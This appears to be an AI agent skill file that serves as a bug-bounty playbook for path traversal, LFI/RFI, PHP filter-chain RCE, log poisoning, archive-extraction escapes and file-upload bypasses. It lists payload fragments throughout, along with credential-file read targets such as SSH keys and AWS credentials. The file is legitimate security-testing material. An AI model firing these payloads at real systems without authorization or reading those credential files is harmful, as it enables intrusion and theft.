---
name: file-path-trust-boundary
description: "Hunt file-path trust-boundary bugs: LFI/RFI/path traversal (incl. PHP filter-chain RCE, log/session poisoning, phar), archive-extraction escapes (Zip Slip, tar symlinks), ImageMagick read sinks, and file-upload validation bypasses (extension/MIME/polyglot, processor SSRF chains). Use when a target takes a filename/path/template parameter, includes or serves files by user input, or accepts uploads that are stored, served, or parsed. Companion to the upload playbook inside web2-api-bug-hunter — this skill owns the path/include side and the deeper upload chains."
---

# File & Path Trust-Boundary Hunting

The recurring shape: user input crosses into a filesystem operation —
include, read, serve, extract, convert, store — and one layer validates a
different representation than the layer that acts. Map which layer sees
what (raw, decoded once, decoded twice, normalized, extension-stripped)
before firing payloads.

## Confirmation gate (read first — LFI is usually blind)

NOT confirmation:
- A different status code or error string for `../../etc/passwd`. The app
  may string-match `../` and return a canned error without touching disk.
- Your input echoed inside an error (`failed to open '/var/www/...'`).
  That is the path formatter, not a read.
- A page that "looks different" (WAF/reflection diffs).

IS confirmation:
- Real file **contents** in the response (`root:x:0:0:` line; PHP source
  that base64-decodes to valid code).
- Blind: a wrapper/filter payload that calls back to a unique-per-sink
  OOB subdomain (DNS + HTTP hit with the server's source IP).
- Blind differential: stable, repeatable length/latency delta across
  known-large file vs missing file vs a second known file (triple check).
- Negative control always paired: `/etc/passwd` vs `/etc/passwd_<rand>` —
  only the real file may return content.

## Surface signals

Parameters: `page file path template view lang module include doc load
read content theme layout component download img pdf report style dir`,
plus JSON fields `filename template path`. Stack signals route the
technique: PHP → wrappers/filter-chain; Java servlet → `WEB-INF/web.xml`,
`classes/`, `application.properties`; Flask/Django → `/proc/self/environ`,
`settings.py`; Node `res.sendFile`/`express.static` → traversal read;
IIS/.NET → `web.config`, `win.ini`.

## Traversal bypass table (match the filter, one variable at a time)

| Filter behaviour | Bypass |
|---|---|
| Strips `../` once | `....//` or `..../\` (re-forms after the strip) |
| Decodes once | double-encode: `..%252f`, `%252e` for dots |
| Blocks literal `..` | encode dots `%2e%2e%2f`; overlong `%c0%ae` (legacy) |
| Appends `.php` | `?` / `#` truncation; null byte `%00` (PHP < 5.3.4 only) |
| Blocks `php://` | case variants `PHP://`, `pHp://`; `data://`, `expect://` |
| Prepends fixed base dir | enough `../` to escape, or absolute path |
| Blocks `/etc/passwd` literal | `/etc/./passwd`, `/etc//passwd` |
| Windows | `..\..\..\windows\win.ini`, `..%5c..%5c` |

## PHP wrappers and the filter-chain upgrade

- Source disclosure: `php://filter/convert.base64-encode/resource=index.php`
  — always base64 source reads; raw `<?php` is executed/swallowed and you
  see nothing. Read source to find further sinks, secrets, the include base.
- **Filter-chain → RCE (the modern default, Synacktiv 2022):** a bare
  `php://filter` *read* primitive becomes RCE with **no upload and no
  writable file** — chained `convert.iconv.*` filters forge an arbitrary
  `<?php ... ?>` payload in memory against `resource=php://temp`, and the
  include executes it. Generator: `synacktiv/php_filter_chain_generator`.
  Payloads run 10–50 KB: if the parameter is length-capped, move to POST
  body or minimise (`<?=...?>`). For blind targets, make the forged
  payload call back OOB. Try this whenever a php:// filter read works,
  even when log poisoning fails (unreadable logs, `open_basedir`).
- `data://` and `php://input` execute inline but REQUIRE
  `allow_url_include=On` — do not assume default config.
- `expect://id` needs the rare expect extension.

## RFI, log/session poisoning, phar

- RFI: include target is a remote URL; needs `allow_url_include=On`.
  Detect without RCE first: point at an OOB URL — a server-side fetch
  callback confirms the include ran even if execution is blocked.
  Appended-extension sinks: truncate with trailing `?` or `#`.
- Log poisoning: verify the log is *readable* via the include BEFORE
  poisoning it. Paths: `/var/log/apache2/access.log`,
  `/var/log/nginx/access.log`, `/var/log/auth.log`, `/proc/self/environ`,
  `/proc/self/fd/*`. Inject via User-Agent / URL path.
- Session poisoning: store payload in a profile field, include
  `/var/lib/php/sessions/sess_<PHPSESSID>` or `/tmp/sess_<id>`.
- `phar://`: crafted PHAR (JPEG magic prepended) + any sink that touches
  file metadata on the attacker path (`file_exists()` etc.) → object
  injection. Pairs with the upload side below.

## Archive and image-processing sinks (no `?file=` needed)

- **Zip Slip / tar-symlink escape:** extraction follows `../../` entry
  names or embedded symlinks out of the target dir. Confirm by writing a
  unique canary outside the extraction dir, never a real payload first.
- **ImageMagick coders:** convert/thumbnail/avatar features read local
  files via `label:@/etc/passwd`, MSL payloads
  (`<image xlink:href="msl:/etc/passwd">`), `msl:`/`ephemeral:`
  pseudo-protocols (ImageTragick family).

## Sensitive read targets

`/etc/passwd`, `/etc/hosts`, `/proc/self/environ`, `/proc/self/cmdline`,
app `.env`, `config.php`, `wp-config.php`, `parameters.yml` (Symfony),
`.git/config`, `.git/HEAD`, `composer.json`, `~/.aws/credentials`,
`~/.ssh/id_rsa`, `/run/secrets/*`; Windows: `web.config`,
`applicationHost.config`, `win.ini`. House discipline: read the minimum
that proves the class (one fingerprint line / redacted sample); secrets
of real users are never enumerated or downloaded wholesale.

## Named version-gated chains (fingerprint first, version is a lead)

- Apache 2.4.49 CVE-2021-41773 / 2.4.50 CVE-2021-42013 — `%2e` path
  normalization traversal → read; RCE with mod_cgi.
- PHP-CGI on Windows CVE-2024-4577 — argument injection (XAMPP stacks).

## File upload — validation and processor chains

(The baseline upload playbook lives in `web2-api-bug-hunter`; this is the
deeper chain set.)

- Bypass table: Content-Type trust (`shell.php` + `image/jpeg` header);
  extension variants `.phtml .php5 .pht .phar`, case `shell.pHp`; double
  extensions both orders; null byte `shell.php%00.jpg`; magic-byte
  polyglots (`GIF89a;` prefix, JPEG/PHP polyglot); `.htaccess` upload to
  re-enable execution in the upload dir (`web.config` on IIS); shell
  metacharacters in the filename itself.
- Magic bytes: JPEG `FF D8 FF` · PNG `89 50 4E 47 0D 0A 1A 0A` · GIF
  `47 49 46 38` · PDF `25 50 44 46` · ZIP/DOCX `50 4B 03 04`.
- Payload classes: SVG stored XSS (fires only when served same-origin,
  unsandboxed); DOCX XXE via parameter-entity DTD in
  `[Content_Types].xml`/`word/document.xml` → blind OOB read; ZIP slip
  and symlink archives; PHAR upload → deserialization sink.
- Processor SSRF: ImageMagick MVG `fill 'url(http://169.254.169.254/...)'`;
  ImageMagick SVG entity pointing at metadata; FFmpeg HLS `.m3u8` segment
  URL / ffconcat file pointing at metadata or an OOB host; HTML→PDF /
  headless-Chrome generators (`@import`, `<iframe src>` to metadata or
  `file:///etc/passwd`; JS-enabled fetch exfil). Metadata access is
  proven by the OOB interaction or the returned content — an accepted
  upload alone proves nothing.
- Confirmation: RCE = real `id`/`whoami` output round-trip; stored XSS =
  fires in a victim-context browser; a file that is uploaded but never
  served, parsed, or reachable is a write-only blob — NOT a finding.

## Severity anchors

Non-sensitive read Medium · read exposing DB/API/cloud credentials or
private keys High · RCE via filter-chain / RFI / log / session / phar /
version-gated CVE Critical. Report exactly what was recovered, never
what is assumed to be there.

---
*Provenance: patterns distilled 2026-11-18 from the public
Claude-BugHunter bundle (elementalsouls, MIT — itself built from
disclosed reports and PortSwigger/Synacktiv research), rewritten in
house method. Unverified against a live target at adoption; validate on
first use.*
